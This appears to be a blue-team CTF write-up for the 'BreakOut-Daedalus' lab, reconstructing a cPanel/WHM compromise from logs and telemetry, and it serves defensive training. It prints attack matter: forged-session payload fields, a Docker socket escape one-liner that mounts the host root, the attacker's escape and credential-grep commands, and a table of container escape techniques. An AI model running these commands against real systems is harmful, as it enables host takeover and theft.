# BreakOut-Daedalus Lab

![image.png](image.png)

# Table of Contents
- [Context](#context)
- [Scenario](#scenario)
- [Initial Access](#initial-access)
- [Command and Channel](#command-and-channel)
- [Internal Reconnaissance](#internal-reconnaissance)
  * [Docker Layer Architecture](#docker-layer-architecture)
- [Credential Access](#credential-access)
- [Container Escape and Lateral Movement to Host](#container-escape-and-lateral-movement-to-host)
  * [Docker Container Escape to Host](#docker-container-escape-to-host)
- [User Level Persistence](#user-level-persistence)
- [Privilege Escalation](#privilege-escalation)
  * [OS Release vs LSB Release](#os-release-vs-lsb-release)
- [Root Level Persistence](#root-level-persistence)
  * [Linux Audit PROCTITLE Command Detection](#linux-audit-proctitle-command-detection)
- [Defense Evasion and Anti Forensics](#defense-evasion-and-anti-forensics)
  * [Linux Timestomping](#linux-timestomping)
- [Final Takeaway](#final-takeaway)
- [Attack Chain](#attack-chain)
  * [Attack Tree](#attack-tree)
- [Artifacts](#artifacts)
- [Lab Insights](#lab-insights)

# Context

Lab link: [https://cyberdefenders.org/blueteam-ctf-challenges/breakout-daedalus/](https://cyberdefenders.org/blueteam-ctf-challenges/breakout-daedalus/)

Suggested tools: Wireshark, Network Miner, Splunk, KAPE, Arsenal Image Mounter, Autopsy, FTK Imager

Tactics: Initial Access, Execution, Persistence, Privilege Escalation, Defense Evasion, Credential Access, Discovery, Lateral Movement, Collection, Command and Control, Exfiltration

# Scenario

On May 13, 2026, the SOC flagged unusual outbound traffic and unexpected privileged process activity on a customer-facing hosting server running cPanel/WHM, shortly after a zero-day authentication bypass in the panel's login flow was publicly disclosed. Which allowing unauthenticated remote attackers to gain access to the control panel. Early indicators suggest the intruder reached well beyond the web application and may still hold access.

Examine the provided SIEM telemetry, host disk image, and network captures to reconstruct the attacker's path through the environment. Trace how the initial foothold was obtained, how access was deepened across isolation boundaries, and what mechanisms were left behind to maintain long-term presence.

![image.png](image%201.png)

# Initial Access

Q1- Which CVE was used for the initial compromise of the cPanel/WHM environment?

Answer: CVE-2026-41940

Reason: Analysis of `access_log`, `error_log`, `login_log`, and `session_log` inside the `cpanel-lab_cpanel-data` Docker volume (`/var/lib/docker/volumes/cpanel-lab_cpanel-data/_data/logs/` on host `web-prod-app01`) confirmed exploitation of `CVE-2026-41940`, a Carriage Return Line Feed (CRLF) injection vulnerability in cPanel and WHM's (Web Host Manager) login and session-loading flow (Common Vulnerability Scoring System (CVSS) 9.8). At `2026-05-13 11:15:06 UTC`, `login_log` recorded a `POST /login/?login_only=1` request that returned `FAILED LOGIN: user password incorrect`, immediately followed by a fully authenticated `GET /cpsess0352932025/json-api/version` request (HTTP 200) with no valid credentials ever supplied.

This mismatch, a failed login immediately followed by a working privileged API session, is the signature of the vulnerability: the attacker forged a `whostmgrsession`/`cpsess` session by injecting CRLF sequences into a malicious `Authorization: Basic` header, bypassing authentication entirely.

```sql
PS C:\Users\Administrator\Desktop\Start Here\Artifacts\web-prod-app01\uploads\auto\var\lib\docker\volumes\cpanel-lab_cpanel-data\_data\logs> Get-ChildItem -Recurse | Select-String -Pattern "52.59.65.1
51"

access_log:474:52.59.65.151 - - [05/13/2026:11:15:06 -0000] "GET /openid_connect/cpanelid HTTP/1.1" 307 0 "-" "python-requests/2.31.0" "-" "-" 2087
access_log:475:52.59.65.151 - root [05/13/2026:11:15:06 -0000] "POST /login/?login_only=1 HTTP/1.1" 401 0 "-" "python-requests/2.31.0" "-" "-" 2087
access_log:476:52.59.65.151 - root [05/13/2026:11:15:06 -0000] "GET / HTTP/1.1" 307 0 "-" "python-requests/2.31.0" "b" "-" 2087
access_log:477:52.59.65.151 - root [05/13/2026:11:15:06 -0000] "GET /scripts2/listaccts HTTP/1.1" 401 0 "-" "python-requests/2.31.0" "-" "-" 2087
access_log:478:52.59.65.151 - root [05/13/2026:11:15:07 -0000] "GET /cpsess0352932025/json-api/version HTTP/1.1" 200 0 "-" "python-requests/2.31.0" "s" "-" 2087
```

Q2- What external IP carried out the primary exploitation and later served as the main attacker infrastructure?

Answer: `52.59.65.151`

Reason: All exploitation activity against WHM (Web Host Manager) on port `2087` on host `web-prod-app01` originated from external IP `52.59.65.151`, using the scripted, non-browser client `python-requests/2.31.0`. This IP appears across `access_log`, `error_log`, `login_log`, and `session_log`, spanning `2026-05-13 11:15:06 UTC` through `2026-05-13 12:56:35 UTC`. Activity included the initial authentication-bypass exploitation and reconnaissance (`whoami`, `rawexec`, `listaccts`, `getdnszone`, `myprivs` via forged session `cpsess0352932025`), followed by two root password resets via forged sessions `cpsess8370327266` and `cpsess4298897282`, establishing credential-based access independent of the original exploit. Consistent source IP, user agent, and Tactics, Techniques, and Procedures (TTPs) across all sessions identify `52.59.65.151` as the primary attacker infrastructure for initial access.

Q3- The attacker began by intentionally sending failed login attempts to obtain a session cookie. What was the exact URI path and parameter they sent the POST request to?

Answer: `/login/?login_only=1`

Reason: `access_log` and `login_log` (`cpanel-lab_cpanel-data` volume, `web-prod-app01`) show three identical failed login attempts from `52.59.65.151`, each a `POST /login/?login_only=1 HTTP/1.1` request returning HTTP 401, at `11:15:06 UTC`, `11:17:42 UTC`, and `12:56:35 UTC` on `2026-05-13`. `login_log` confirms each was logged as `FAILED LOGIN whostmgrd: user password incorrect`. Despite the failed authentication, each attempt was immediately followed by a successfully authenticated `cpsess` API session, consistent with the attacker using the deliberately failed login as the vector to smuggle the CRLF-injected `Authorization` header exploited in `CVE-2026-41940`, rather than as a genuine credential-based login attempt.

```sql
PS C:\Users\Administrator\Desktop\Start Here\Artifacts\web-prod-app01\uploads\auto\var\lib\docker\volumes\cpanel-lab_cpanel-data\_data\logs> Get-ChildItem -Recurse | Select-String -Pattern "52.59.65.151" | Select-String -Pattern "POST"

access_log:475:52.59.65.151 - root [05/13/2026:11:15:06 -0000] "POST /login/?login_only=1 HTTP/1.1" 401 0 "-" "python-requests/2.31.0" "-" "-" 2087
access_log:491:52.59.65.151 - root [05/13/2026:11:17:42 -0000] "POST /login/?login_only=1 HTTP/1.1" 401 0 "-" "python-requests/2.31.0" "-" "-" 2087
access_log:1045:52.59.65.151 - root [05/13/2026:12:56:28 -0000] "POST /login/?login_only=1 HTTP/1.1" 401 0 "-" "python-requests/2.31.0" "-" "-" 2087
login_log:2:[2026-05-13 11:15:06 +0000] info [whostmgrd] 52.59.65.151 - root "POST /login/?login_only=1 HTTP/1.1" FAILED LOGIN whostmgrd: user password incorrect
login_log:4:[2026-05-13 11:17:42 +0000] info [whostmgrd] 52.59.65.151 - root "POST /login/?login_only=1 HTTP/1.1" FAILED LOGIN whostmgrd: user password incorrect
login_log:8:[2026-05-13 12:56:28 +0000] info [whostmgrd] 52.59.65.151 - root "POST /login/?login_only=1 HTTP/1.1" FAILED LOGIN whostmgrd: user password incorrect
```

Q4- During the exploitation process, the threat actor made a request to discover the canonical host, which confirms the requests were automated rather than manual. What is the HTTP status code, endpoint, and User-Agent used in this request?

Answer: `307`, `/openid_connect/cpanelid`, `python-requests/2.31.0`

Reason: `access_log` (`cpanel-lab_cpanel-data` volume, `web-prod-app01`) shows `52.59.65.151` issuing `GET /openid_connect/cpanelid HTTP/1.1` at `2026-05-13 11:15:06 UTC`, returning HTTP 307 (Temporary Redirect), with `User-Agent: python-requests/2.31.0`. This request precedes each of the three failed-login/session-forging cycles observed (`11:15:06`, `11:17:42`, `12:56:28` UTC), indicating the attacker's tooling programmatically resolved the panel's canonical hostname via redirect before constructing each forged-session request, consistent with a scripted exploit tool rather than manual browser-driven interaction.

```sql
PS C:\Users\Administrator\Desktop\Start Here\Artifacts\web-prod-app01\uploads\auto\var\lib\docker\volumes\cpanel-lab_cpanel-data\_data\logs> Get-ChildItem -Recurse | Select-String -Pattern "52.59.65.151"

access_log:474:52.59.65.151 - - [05/13/2026:11:15:06 -0000] "GET /openid_connect/cpanelid HTTP/1.1" 307 0 "-" "python-requests/2.31.0" "-" "-" 2087
```

Q5- What exact `cp_security_token` value was identified in the forged-session evidence?

Answer: `cpsess0352932025`

Reason: `access_log` (`cpanel-lab_cpanel-data` volume, `web-prod-app01`) shows the first forged session token, `cpsess0352932025`, first appearing at `2026-05-13 11:15:07 UTC` in `GET /cpsess0352932025/json-api/version HTTP/1.1` (HTTP 200), a fully authenticated API call succeeding immediately after the deliberately failed login at `11:15:06 UTC`. This token was never issued through a legitimate authenticated login (per `login_log`'s `FAILED LOGIN`/`DEFERRED LOGIN` entries at the same timestamp), confirming it was forged via the `CVE-2026-41940` CRLF injection rather than obtained through normal session issuance. The attacker reused this token for reconnaissance commands (`whoami`, `rawexec`, `listaccts`, `getdnszone`, `myprivs`) before rotating to new forged tokens (`cpsess8370327266`, `cpsess4298897282`) for subsequent password-reset actions.

Q6- During the exploit's second stage, a payload was injected to forge a session. What was the exact value assigned to the timestamp variable in the payload?

Answer: `9999999999, 2286-11-20`

Reason: Splunk query `index=* "cpsess8370327266" "52.59.65.151"` surfaced the raw forged-session record for the exploit's second stage, the session that executed the root password reset. The record shows `successful_internal_auth_with_timestamp=9999999999`, alongside the injected `user=root` and `hasroot=1` properties, confirming the CRLF-injection payload identified in `CVE-2026-41940`. The value `9999999999` is the maximum practical 10-digit Unix epoch, converting to `2286-11-20`, a deliberately far-future value used to guarantee the forged session never appears expired to any expiry-check logic, rather than reflecting the actual attack time. The record also corroborates `tfa_verified=1` (bypassing Two-Factor Authentication (2FA)) and `origin_as_string=address=52.59.65.151,app=whostmgrd,method=badpass`, matching the filesystem-derived evidence from `access_log`/`error_log`/`login_log` for the same session (`cpsess8370327266`, first root password reset at `2026-05-13 11:17:44 UTC`).

```sql
index=* "cpsess8370327266" "52.59.65.151"

local_port=2087
hulk_registered=0
pass=x
successful_internal_auth_with_timestamp=9999999999
user=root
tfa_verified=1
hasroot=1
origin_as_string=address=52.59.65.151,app=whostmgrd,method=badpass
local_ip_address=192.168.200.10
external_validation_token=TlXV1Ztv4WZPJF96
cp_security_token=/cpsess8370327266
user=root
ip_address=52.59.65.151
tfa_verified=0
port=37970
login_theme=cpanel
```

Q7- To confirm they successfully obtained root access via the forged session, the attacker made an API request. Which WHM API endpoint returned a 200 OK status to verify this?

Answer: `/json-api/version`

Reason: `access_log` (`cpanel-lab_cpanel-data` volume, `web-prod-app01`) shows `52.59.65.151` calling `GET /cpsess8370327266/json-api/version HTTP/1.1` at `2026-05-13 11:17:42 UTC`, returning HTTP 200. This mirrors an identical check performed during the first forged session (`GET /cpsess0352932025/json-api/version`, `11:15:07 UTC`, also 200). The `json-api/version` endpoint is a low-risk, low-privilege WHM API call, a natural first API call to sanity-check that a forged session token is actually accepted and authenticated before attempting higher-impact actions (recon commands, password reset), consistent with the attacker validating exploit success before proceeding.

Q8- Before changing the root password, which XML-API function did the attacker try first and fail to use?

Answer: `run_script`

Reason: At `2026-05-13 11:16:41 UTC`, `access_log` (`sourcetype=webapp:access`, `web-prod-app01`) recorded `52.59.65.151` requesting `GET /cpsess0352932025/json-api/scripts/run_script?api.version=1&script=whoami HTTP/1.1` (HTTP 200). The corresponding `error_log` entry (`sourcetype=webapp:error`), timestamped to the same second, shows the application-layer rejection: `[xml-api] Unknown app ("run_script") requested for this version (1) of the API. [run_script] version [1]`.

`error_log` does not itself carry client IP metadata; it is generated by the XML-API application module, which logs internal error conditions without re-recording connection-level context already captured by `access_log`. Attribution to `52.59.65.151` is established through timestamp correlation between the two independently scoped logs, rather than any field within `error_log` itself. This confirms the attacker's first attempt to execute arbitrary commands via the `run_script` XML-API function failed due to an invalid or unrecognized API function name, preceding the successful root password reset at `11:17:44 UTC` via the `passwd` endpoint.

```sql
index=* "run_script"
```

![image.png](image%202.png)

Q9- At what exact UTC time was the root password first changed through the WHM XML-API after the forged session succeeded?

Answer: `2026-05-13 11:17`

Reason: `error_log` (`sourcetype=webapp:error`, `cpanel-lab_cpanel-data` volume, `web-prod-app01`) records the first successful root password change at `2026-05-13 11:17:44 UTC`: `[xml-api] Password change successful: initiator=root target_user=root source_ip=52.59.65.151 origin=whm timestamp=Wed May 13 11:17:44 2026`. This is corroborated by `access_log`, which shows the triggering request `GET /cpsess8370327266/json-api/passwd?api.version=1&user=root&password=__HIDDEN__ HTTP/1.1` (HTTP 200) at `11:17:43 UTC`, one second prior, the API call and its logged success being part of the same request/response cycle. This marks the point at which the attacker converted the forged, exploit-dependent WHM session into durable, credential-based persistence.

# Command and Channel

Q10- What destination port received the first reverse shell from the compromised container?

Answer: `4444`

Reason: Attacker infrastructure `52.59.65.151` received an outbound connection from the compromised container `192.168.200.10` on destination port `4444` at `2026-05-13 11:19:35 UTC` (source port `49436`), roughly two minutes after the forged-session root password reset at `11:17:44 UTC`. The timing suggests the attacker used the newly obtained root access or remote code execution (RCE) to open a reverse shell back to their own infrastructure; port `4444` is a common default listener for post-exploitation frameworks such as Metasploit and `netcat`.

# Internal Reconnaissance

Q11- While enumerating the system, the threat actor downloaded a suspicious bash script. What was the script file name? After inspecting the captured traffic of the C2 communication, identify the real name of the used tool as it is in the script git source and the version included in the top part of the script? Answer format: `filename.sh`, `toolName`, `VERSION="x"`

Answer: `4494b61b29e7fed62000b8b9104fb990.sh`, `linPEAS`, `VERSION="ng"`

Reason: During internal enumeration, the compromised `cpanel-target` container (`192.168.200.10`) issued an outbound HTTP GET to `52.59.65.151:80` at `2026-05-13 11:26:14 UTC`, retrieving a bash script over the established Command and Control (C2) channel. The reassembled HTTP response identifies the requested object as `4494b61b29e7fed62000b8b9104fb990.sh`, a 32-character hex-named file consistent with an automated staging convention rather than a human-chosen name.

Inspection of the script body shows a header declaring `VERSION="ng"` alongside an advisory string restricting use to authorized penetration testing, both hallmarks of the PEASS-ng privilege-escalation enumeration suite. The script's variable naming (`MACPEAS`) does not identify the tool itself; it is a runtime OS-detection flag, conditionally set only when `uname` reports Darwin (macOS). Since the target host is Linux, that condition evaluates false, confirming the deployed tool is the Linux-targeted variant of the suite, linPEAS, used to enumerate local privilege escalation vectors following the initial root-password compromise.

```bash
# from Network Miner, file traffic.pcap10
13039	13039	4494b61b29e7fed62.sh	sh	1 062 554 B	52.59.65.151 [52.59.65.151]	TCP 80	192.168.200.10	TCP 47882	HttpGetNormal	2026-05-13 11:26:14 UTC	C:\Users\Administrator\Desktop\Start Here\Tools\Network Analysis\NetworkMiner\AssembledFiles\52.59.65.151\TCP-80\4494b61b29e7fed62.sh	52.59.65.151/4494b61b29e7fed62000b8b9104fb990.sh

# 4494b61b29e7fed62000b8b9104fb990.sh
#!/bin/sh
VERSION="ng"
<SNIP>
if uname 2>/dev/null | grep -q 'Darwin' || /usr/bin/uname 2>/dev/null | grep -q 'Darwin'; then MACPEAS="1"; else MACPEAS=""; fi
```

Q12- Where did the attacker save the output from the downloaded enumeration script?

Answer: `/tmp/recon.txt`

Reason: Following execution of the downloaded linPEAS enumeration script, the attacker redirected its output to `/tmp/recon.txt` on the compromised `cpanel-target` container. This path was not visible through network capture, since output redirection is a local filesystem operation with no corresponding traffic. It was likewise absent from Sysmon FileCreate telemetry, consistent with the container's isolated activity not being captured by host-level Sysmon logging routed through `/var/log/syslog`. The output location was instead recovered directly from the container's filesystem artifacts, confirming the attacker retained the enumeration results on disk following the recon phase rather than exfiltrating them immediately.

Q13- What is the full file path from the Overlay diff layer that was used to store the output of the downloaded reconnaissance script?

Answer: `/var/lib/docker/overlay2/f375d8ab818b3819079a785e9678608ec02a40feda37cb1858159e7eaae2b211/diff/tmp/recon.txt`

Reason: Because `/tmp` is not defined as a named Docker volume for the `cpanel-target` container, the file written to `/tmp/recon.txt` was persisted in the container's `overlay2` writable layer rather than on a host-mapped volume path. The corresponding artifact was located on the Docker host at `/var/lib/docker/overlay2/f375d8ab818b3819079a785e9678608ec02a40feda37cb1858159e7eaae2b211/diff/tmp/recon.txt`, confirming that `overlay2`'s per-container `diff/` directory mirrors the container's internal filesystem paths for any writes made outside of mounted volumes. This provides host-side forensic access to attacker-generated files even without shell access into the running container itself.

![image.png](image%203.png)

## Docker Layer Architecture

**Image layers vs the container layer**

A Dockerfile builds layers at **build time**. Each filesystem-affecting instruction (`RUN`, `COPY`, `ADD`) creates one new read-only layer, stacked on whatever came before it. `FROM` doesn't add a layer, it inherits the base image's stack. Instructions that only touch metadata (`ENV`, `EXPOSE`, `CMD`, `LABEL`) don't create layers at all.

These image layers are shared and reused. If you run 100 containers from the same image, all 100 share that one set of read-only layers on disk.

A container gets its own writable layer at **run time**, created once when you `docker run` or `docker create`. Every file the container writes during its lifetime, logs, temp files, downloaded tools, lands in that one writable layer. Stopping and starting the same container keeps the same writable layer; only creating a new container allocates a new one. `docker commit` is the bridge between the two contexts: it freezes a container's current writable layer into a new, permanent, read-only image layer. That doesn't happen automatically.

**Overlay2: the storage driver**

`overlay2` is the driver that stacks the read-only image layers and adds one writable layer per running container, then presents it all as a single filesystem. Each layer/container gets a directory under `/var/lib/docker/overlay2/<hash>/` with four parts:

- `lower` — pointer(s) to the read-only image layers underneath
- `diff` — the container's own writable layer; anything new or changed at runtime lands here
- `merged` — the unified view the running process actually sees, `lower` + `diff` combined
- `work` — internal bookkeeping, not something you'd inspect

Modifying an existing file (not just creating a new one) triggers "copy-up": the whole file is copied from the read-only lower layer into `diff` before the change is applied. The original in the image layer is untouched.

**Volumes vs the writable layer**

A named volume (or bind mount) is a deliberate override: it binds one container-internal path to one host directory, instead of letting that path fall through to `overlay2` storage. There's no requirement the names match, a volume named `cpanel-data` can be mounted at `/usr/local/cpanel/logs`.

You can mount several separate host directories to several different container paths in the same container (each a distinct bind), but you can't merge two different container paths into the same host directory as one mount. What you can't get is two container paths resolving to the identical host inode.

Anything **not** explicitly mounted still falls through to `overlay2` and lands in that container's `diff/` folder, ephemeral, and gone once the container is removed. Anything **explicitly mounted** writes straight to the host path, bypassing the writable layer entirely, and survives independently of any single container's lifecycle.

**Updating an image**

`docker build` never patches an image in place, it produces a new image (typically a new tag), reusing unchanged layers from the build cache and rebuilding everything after the first changed instruction. Already-running containers keep running against whatever layers they started from, Docker doesn't retroactively swap layers under a live container. Swapping to the new image means stopping the old container and running a new one, which starts with a brand-new, empty writable layer, none of the old container's runtime writes carry over automatically.

This is exactly what named volumes are for: put anything you need to persist across that redeployment (state, data files) into a volume, so it survives the container swap even though the writable layer doesn't.

**Forensic relevance**

On a compromised container, anything the attacker wrote to an unmounted path (e.g. `/tmp/recon.txt`) is recoverable directly from the host at `/var/lib/docker/overlay2/<container-id>/diff/<path>`, since `overlay2`'s per-container `diff/` directory mirrors the container's internal filesystem for any writes made outside mounted volumes. That gives host-side forensic access to attacker-generated files even without shell access into the running container itself.

![docker_layer_architecture.png](docker_layer_architecture.png)

# Credential Access

Q14- Which Docker command did the attacker run to inspect the compromised container for secrets, and what grep pattern did they use while hunting for secrets in the output? Answer format: `command | grep -pattern "keywords”`

Answer: `docker inspect cpanel-target | grep -iE "pass|secret|key|token"`

Reason: At `2026-05-13 12:55:35 UTC`, the user `dockerlab` executed a piped command from an interactive bash shell (`ParentProcessGuid {ec21e422-6f8f-6a04-2d63-67d09d580000}`, PID `165807`) on host `web-prod-app01`, inspecting the compromised container's configuration for exposed secrets. Sysmon recorded this as two discrete child ProcessCreate events sharing the identical parent process and occurring approximately one millisecond apart: first `/usr/bin/docker` executing `docker inspect cpanel-target` (PID `175113`), followed immediately by `/usr/bin/grep` executing `grep --color=auto -iE pass|secret|key|token` (PID `175114`). The shared parent process identifiers and near-simultaneous timestamps confirm these were the two halves of a single piped command rather than unrelated activity, reconstructing the attacker's full action as `docker inspect cpanel-target | grep -iE "pass|secret|key|token"`, used to hunt for credentials or tokens embedded in the container's inspected configuration output.

```bash
index=* "grep" "<EventID>1<\/EventID>" "secret"
| rex field=_raw "Name=\"CommandLine\">(?<CommandLine>.*?)</Data>"
|table _time, CommandLine

2026-05-13T12:55:35.531622+00:00 ip-10-10-3-52 sysmon: 
<Event>
	<System>
		<Provider Name="Linux-Sysmon" Guid="{ff032593-a8d3-4f13-b0d6-01fc615a0f97}"/>
		<EventID>1</EventID>
		<Version>5</Version>
		<Level>4</Level>
		<Task>1</Task>
		<Opcode>0</Opcode>
		<Keywords>0x8000000000000000</Keywords>
		<TimeCreated SystemTime="2026-05-13T12:55:35.531493000Z"/>
		<EventRecordID>140339</EventRecordID>
		<Correlation/>
		<Execution ProcessID="12147" ThreadID="12147"/>
		<Channel>Linux-Sysmon/Operational</Channel>
		<Computer>web-prod-app01</Computer>
		<Security UserId="0"/>
	</System>
	<EventData>
		<Data Name="RuleName">ProcessCreate</Data>
		<Data Name="UtcTime">2026-05-13 12:55:35.962</Data>
		<Data Name="ProcessGuid">{ec21e422-74c7-6a04-31b3-1c88b0610000}</Data>
		<Data Name="ProcessId">175114</Data>
		<Data Name="Image">/usr/bin/grep</Data>
		<Data Name="CommandLine">grep --color=auto -iE pass|secret|key|token</Data>
		<Data Name="CurrentDirectory">/home/dockerlab</Data>
		<Data Name="User">dockerlab</Data>
		<Data Name="LogonGuid">{ec21e422-6f8e-6a04-4c04-000002000000}</Data>
		<Data Name="LogonId">1100</Data>
		<Data Name="TerminalSessionId">88</Data>
		<Data Name="IntegrityLevel">no level</Data>
		<Data Name="Hashes">SHA256=20a35a4c18f2fe9e6305c1cbf866b9c0fcc3f957132ae66028c99ec353bb0a80</Data>
		<Data Name="ParentProcessGuid">{ec21e422-6f8f-6a04-2d63-67d09d580000}</Data>
		<Data Name="ParentProcessId">165807</Data>
		<Data Name="ParentImage">/usr/bin/bash</Data>
		<Data Name="ParentCommandLine">-bash</Data>
		<Data Name="ParentUser">dockerlab</Data>
	</EventData>
</Event>

index=* "docker inspect"
| rex field=_raw "Name=\"CommandLine\">(?<CommandLine>.*?)</Data>"
|table _time, CommandLine

2026-05-13T12:55:35.530675+00:00 ip-10-10-3-52 sysmon: 
<Event>
	<System>
		<Provider Name="Linux-Sysmon" Guid="{ff032593-a8d3-4f13-b0d6-01fc615a0f97}"/>
		<EventID>1</EventID>
		<Version>5</Version>
		<Level>4</Level>
		<Task>1</Task>
		<Opcode>0</Opcode>
		<Keywords>0x8000000000000000</Keywords>
		<TimeCreated SystemTime="2026-05-13T12:55:35.530468000Z"/>
		<EventRecordID>140338</EventRecordID>
		<Correlation/>
		<Execution ProcessID="12147" ThreadID="12147"/>
		<Channel>Linux-Sysmon/Operational</Channel>
		<Computer>web-prod-app01</Computer>
		<Security UserId="0"/>
	</System>
	<EventData>
		<Data Name="RuleName">ProcessCreate</Data>
		<Data Name="UtcTime">2026-05-13 12:55:35.962</Data>
		<Data Name="ProcessGuid">{ec21e422-74c7-6a04-7059-02e103630000}</Data>
		<Data Name="ProcessId">175113</Data>
		<Data Name="Image">/usr/bin/docker</Data>
		<Data Name="CommandLine">docker inspect cpanel-target</Data>
		<Data Name="CurrentDirectory">/home/dockerlab</Data>
		<Data Name="User">dockerlab</Data>
		<Data Name="LogonGuid">{ec21e422-6f8e-6a04-4c04-000002000000}</Data>
		<Data Name="LogonId">1100</Data>
		<Data Name="TerminalSessionId">88</Data>
		<Data Name="IntegrityLevel">no level</Data>
		<Data Name="Hashes">SHA256=2db69ee59c509737c93b909ce5bf5122211e74f662f1088ee911e441c495cc3f</Data>
		<Data Name="ParentProcessGuid">{ec21e422-6f8f-6a04-2d63-67d09d580000}</Data>
		<Data Name="ParentProcessId">165807</Data>
		<Data Name="ParentImage">/usr/bin/bash</Data>
		<Data Name="ParentCommandLine">-bash</Data>
		<Data Name="ParentUser">dockerlab</Data>
	</EventData>
</Event>
```

# Container Escape and Lateral Movement to Host

Q15- Which mounted Docker resource inside the container made the host escape possible?

Answer: `/var/docker.sock`

Reason: The `cpanel-target` container had the Docker daemon's control socket bind-mounted inside it at `/var/docker.sock`, exposing the same interface normally reserved for the host's own Docker CLI and daemon communication (`/var/run/docker.sock`). This artifact was identified via a Sysmon `ProcessCreate` event capturing a `grep` command executed against mount information, whose output listed `/docker.sock /var/docker.sock rw,nosuid,nodev shared:812` alongside a `tmpfs` entry, confirming the socket was accessible read-write from within the container's namespace.

Since any process capable of writing to this socket can issue arbitrary commands to the host's Docker daemon, including instructing it to launch a new container with the host filesystem bind-mounted in, this mount effectively nullified the container's isolation boundary and provided the attacker a direct path to host-level compromise, representing a critical Docker misconfiguration rather than an inherent product flaw.

```bash
index=* "grep" "<EventID>1<\/EventID>" "docker.sock"
| rex field=_raw "Name=\"CommandLine\">(?<CommandLine>.*?)</Data>"
|table _time, CommandLine
```

![image.png](image%204.png)

## Docker Container Escape to Host

**Offsec**

The core problem is a boundary violation: something host-only, privileged, or admin-scoped ends up reachable from inside a container that's supposed to be untrusted.

**Simple 101 example — Docker socket escape:**

```bash
docker -H unix:///var/run/docker.sock run -v /:/host --privileged -it alpine chroot /host sh
```

If a container has `/var/run/docker.sock` bind-mounted in, it can talk to the *host's* Docker daemon directly, since the socket carries no fine-grained permission model. The command above asks that daemon to spin up a brand-new privileged container with the entire host filesystem (`/`) mounted at `/host`, then `chroot`s into it. The new container isn't sandboxed from the original one, it *is* the host, with root.

This isn't Docker's default behavior, it requires someone to have added `-v /var/run/docker.sock:/var/run/docker.sock` to a container's config, usually for a legitimate-sounding reason (CI/CD runners, monitoring dashboards like Portainer, "Docker-in-Docker" shortcuts, copy-pasted compose examples) without realizing it's equivalent to handing that container root on the host.

**Sibling patterns, same root cause:**

| Pattern | Mechanism |
| --- | --- |
| `--privileged` flag | Disables seccomp, AppArmor/SELinux, most capability restrictions; container gets raw device access |
| Mounting `/` or `/host` | Root inside the container can read/write anything on the host disk directly |
| `hostPID`/`hostNetwork` (K8s) | Shares the host's process or network namespace with the container |
| Excess capabilities (`CAP_SYS_ADMIN`, `CAP_SYS_PTRACE`) | Enough to remount filesystems, manipulate namespaces, or attach to host processes |
| Writable `/proc`/`/sys` from host | Abused via the cgroup `release_agent` technique to run an arbitrary command as host root |
| Docker daemon TCP API (port `2375`) without TLS | Same effect as the socket mount, reachable over the network instead of locally |
| Mounted host SSH keys / cloud creds / K8s service account tokens | Not a namespace escape, but functionally equivalent: hands the container a legitimate credential to walk onto the host or control plane |

**Defsec**

**Detection:**

- Flag containers with `/var/run/docker.sock` in their mount list (`docker inspect` or admission-controller policy) — there's rarely a legitimate reason for a workload container to hold it.
- Monitor for `docker run --privileged`, `v /:/...`, or new containers spawned with host mount points, in process-creation telemetry (Sysmon/`auditd`) parented by an existing container's shell.
- Watch for writes to cgroup `release_agent` files, and for unexpected `chroot`/`nsenter`/`setns` calls from container processes.
- Alert on inbound connections to `2375/tcp` without mutual TLS.

**Mitigation:**

- Never mount the Docker socket into untrusted or general-purpose containers; if a container genuinely needs to manage others, use a scoped API proxy (e.g. Docker Socket Proxy) rather than the raw socket.
- Avoid `-privileged`; use `-cap-drop=ALL` and add back only the specific capabilities a workload needs.
- Run rootless Docker where feasible, and apply seccomp/AppArmor profiles instead of relying on defaults alone.
- Require TLS + auth on any exposed daemon API; don't expose `2375` at all if avoidable.
- For stronger isolation than namespaces provide, use a sandboxed runtime (gVisor, Kata Containers) for untrusted workloads.

Q16- Which container image was pulled immediately before the rogue escape container was created?

Answer: `alpine:latest`

Reason: The image `alpine:latest` was pulled immediately prior to the rogue container's creation, invoked implicitly as part of a single `docker run` command rather than via a separate `docker pull` step, which is why no distinct `docker pull` event exists in the collected telemetry. At `2026-05-13 12:31:27 UTC`, the attacker (user `dockerlab`, host `web-prod-app01`) executed `docker run -d --name svc-health-1778675487 -v /:/hostfs:rw --rm alpine:latest sh -c ...`, which both triggered the daemon's on-demand pull of `alpine:latest` (Docker pulls automatically when an image isn't already cached locally) and immediately instantiated the container from it, bind-mounting the entire host root filesystem (`/`) read-write into the container at `/hostfs`.

```bash
index=* "docker run"
| rex field=_raw "Name=\"CommandLine\">(?<CommandLine>.*?)</Data>"
| table _time, CommandLine
```

![image.png](image%205.png)

Q17- What was the full name of the rogue container created during the Docker-socket escape sequence?

Answer: `svc-health-1778675487`

Reason: During the Docker-socket escape sequence, the attacker created a rogue container named `svc-health-1778675487`, deliberately disguised to resemble a legitimate health-check or monitoring service rather than malicious tooling. The container was launched at `2026-05-13 12:31:27 UTC` from the root shell session (`ParentProcessGuid {ec21e422-5e55-6a04-387d-b040705d0000}`, PID `74804`) via `docker run -d --name svc-health-1778675487 -v /:/hostfs:rw --rm alpine:latest sh -c ...`, bind-mounting the entire host filesystem read-write into the container to plant a persistent SSH backdoor on the host, then self-terminating via the `--rm` flag once its task completed.

Q18- What was the name of the second rogue container created by the attacker during the socket abuse phase?

Answer: `nervous_gauss`

Reason: The second rogue container created during the Docker-socket escape sequence was `nervous_gauss` (container ID `3b9636e315b071d89154ea349d494eb9425372f52d82de9657e7d4e3ffb201e3`), an auto-generated Docker default name assigned because the attacker omitted a `--name` flag on this invocation. Its full lifecycle was reconstructed directly from the Docker daemon's own event stream (`docker-events.jsonl`, `sourcetype docker:events`), the most authoritative available source for container lifecycle timing since it originates from the daemon itself rather than an external process-monitoring layer.

The container was created at `2026-05-13 12:32:06.447 UTC` from the `alpine:latest` image, attached at `12:32:06.462`, joined the bridge network at `12:32:06.849`, and began executing at `12:32:06.923` via `docker run --rm -v /home/dockerlab/.ssh:/check:ro alpine:latest cat /check/authorized_keys`, mounting the host's `.ssh` directory read-only to confirm that the SSH backdoor key planted by the first rogue container (`svc-health-1778675487`) had been successfully written. The container disconnected from the network at `12:32:07.096`, exited cleanly at `12:32:07.156` (`exitCode: 0`, `execDuration: 0`), and was destroyed at `12:32:07.194` per the `--rm` flag, giving a total lifecycle of approximately 747 milliseconds, consistent with a near-instantaneous verification task rather than any sustained activity.

```bash
index=* "container"  sourcetype="docker:events"
| stats count by Actor.Attributes.name

Actor.Attributes.name	count
cpanel-target	339
bridge	2
alpine	1
cpanel-lab-target	1
nervous_gauss	1
svc-health-1778675487	1
```

```bash
